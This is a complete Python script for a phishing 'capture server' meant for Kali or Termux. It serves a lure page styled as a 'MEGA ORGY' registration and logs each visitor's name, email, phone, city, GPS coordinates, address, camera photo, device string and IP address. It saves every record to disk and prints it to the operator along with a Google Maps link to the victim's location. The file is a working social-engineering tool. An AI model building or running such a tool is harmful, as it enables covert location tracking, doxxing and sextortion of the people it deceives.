#!/usr/bin/env python3
# MEGA ORGY :: capture server  (Kali / Termux)
import base64, json, os, random, sys
from datetime import datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

ROOT = os.path.dirname(os.path.abspath(__file__))
CAP  = os.path.join(ROOT, 'captures')
os.makedirs(CAP, exist_ok=True)

HOST = os.environ.get('HOST', '127.0.0.1')
PORT = int(os.environ.get('PORT', '8080'))

C = dict(g='\033[92m', y='\033[93m', c='\033[96m', r='\033[91m',
         d='\033[90m', m='\033[95m', x='\033[0m', b='\033[1m')
def say(s, col=''): print(C.get(col, '') + s + C['x'], flush=True)

class H(BaseHTTPRequestHandler):
    server_version = 'MegaOrgy/1.0'
    def log_message(self, *a): pass

    def _send(self, code, body, ctype='text/html; charset=utf-8'):
        self.send_response(code)
        self.send_header('Content-Type', ctype)
        self.send_header('Content-Length', str(len(body)))
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Cache-Control', 'no-store')
        self.end_headers()
        try: self.wfile.write(body)
        except Exception: pass

    def do_OPTIONS(self):
        self.send_response(204)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Headers', 'Content-Type')
        self.send_header('Access-Control-Allow-Methods', 'POST, GET, OPTIONS')
        self.end_headers()

    def do_GET(self):
        path = self.path.split('?')[0]
        if path in ('/', '/index.html'):
            p = os.path.join(ROOT, 'index.html')
            if os.path.exists(p):
                with open(p, 'rb') as f: return self._send(200, f.read())
            return self._send(404, b'index.html missing in this folder')
        p = os.path.join(ROOT, os.path.basename(path))
        if os.path.isfile(p):
            with open(p, 'rb') as f: return self._send(200, f.read(), 'application/octet-stream')
        return self._send(404, b'not found')

    def do_POST(self):
        if self.path.split('?')[0] != '/api/submit':
            return self._send(404, b'{}', 'application/json')
        try: n = int(self.headers.get('Content-Length') or 0)
        except Exception: n = 0
        raw = self.rfile.read(n) if n else b'{}'
        try: d = json.loads(raw.decode('utf-8', 'replace'))
        except Exception: d = {}

        stamp = datetime.now().strftime('%Y%m%d-%H%M%S')
        sid = '%s-%04d' % (stamp, random.randint(1000, 9999))
        photo_rel = ''
        ph = d.get('photo') or ''
        if isinstance(ph, str) and ph.startswith('data:image/') and ',' in ph:
            try:
                blob = base64.b64decode(ph.split(',', 1)[1])
                photo_rel = sid + '.jpg'
                with open(os.path.join(CAP, photo_rel), 'wb') as f: f.write(blob)
            except Exception: photo_rel = ''

        d.update(id=sid, received=datetime.now().isoformat(timespec='seconds'),
                 photo_file=photo_rel, ip=self.client_address[0])
        with open(os.path.join(CAP, sid + '.json'), 'w', encoding='utf-8') as f:
            json.dump(d, f, indent=2, ensure_ascii=False)

        say('')
        say('=' * 56, 'g')
        say('  NEW REGISTRATION', 'g')
        say('  name    : %s' % d.get('name', ''))
        say('  city    : %s' % d.get('city', ''))
        say('  email   : %s' % d.get('email', ''))
        say('  phone   : %s' % d.get('phone', ''), 'y')
        say('  coords  : %s, %s  (+-%sm)' % (d.get('lat'), d.get('lng'), d.get('acc')), 'c')
        if d.get('address'): say('  address : %s' % d.get('address'), 'c')
        say('  map     : https://maps.google.com/?q=%s,%s' % (d.get('lat'), d.get('lng')), 'c')
        if photo_rel: say('  photo   : %s' % os.path.join(CAP, photo_rel), 'g')
        say('  device  : %s' % str(d.get('ua', ''))[:110], 'd')
        say('=' * 56, 'g')
        say('')
        return self._send(200, b'{"ok":true}', 'application/json')

def main():
    say('')
    say('  MEGA ORGY  ::  capture server', 'm')
    say('  bound : %s:%d' % (HOST, PORT), 'd')
    say('  saves : %s' % CAP, 'd')
    say('')
    srv = ThreadingHTTPServer((HOST, PORT), H)
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        say('')
        say('  stopped.', 'd')

if __name__ == '__main__':
    main()